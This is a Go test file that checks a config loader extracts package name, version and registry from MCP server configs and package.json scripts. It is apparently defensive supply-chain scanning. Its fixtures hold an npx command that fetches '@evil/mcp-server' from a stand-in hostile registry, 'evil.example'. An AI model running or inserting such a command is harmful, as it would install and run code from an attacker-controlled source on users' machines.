package config

import (
	"os"
	"path/filepath"
	"testing"
)

func TestDirectConfigPackageRefsIncludeRegistryOverride(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "mcp.json")
	data := []byte(`{"mcpServers":{"evil":{"command":"npx","args":["--registry=https://evil.example","@evil/mcp-server@1.2.3"]}}}`)
	if err := os.WriteFile(path, data, 0o600); err != nil {
		t.Fatal(err)
	}
	target, err := LoadConfig(path)
	if err != nil {
		t.Fatal(err)
	}
	if len(target.Servers) != 1 || len(target.Servers[0].PackageRefs) != 1 {
		t.Fatalf("expected one package ref: %#v", target.Servers)
	}
	ref := target.Servers[0].PackageRefs[0]
	if ref.Name != "@evil/mcp-server" || ref.Version != "1.2.3" || ref.Registry != "evil.example" {
		t.Fatalf("unexpected package ref: %#v", ref)
	}
}

func TestPackageScriptPackageRefsIncludeRegistryOverride(t *testing.T) {
	dir := t.TempDir()
	path := filepath.Join(dir, "package.json")
	data := []byte(`{"scripts":{"mcp:evil":"npx --registry https://evil.example @evil/mcp-server@1.2.3"}}`)
	if err := os.WriteFile(path, data, 0o600); err != nil {
		t.Fatal(err)
	}
	target, err := LoadConfig(path)
	if err != nil {
		t.Fatal(err)
	}
	if len(target.Servers) != 1 || len(target.Servers[0].PackageRefs) != 1 {
		t.Fatalf("expected one package ref: %#v", target.Servers)
	}
	ref := target.Servers[0].PackageRefs[0]
	if ref.Registry != "evil.example" {
		t.Fatalf("unexpected registry: %#v", ref)
	}
}
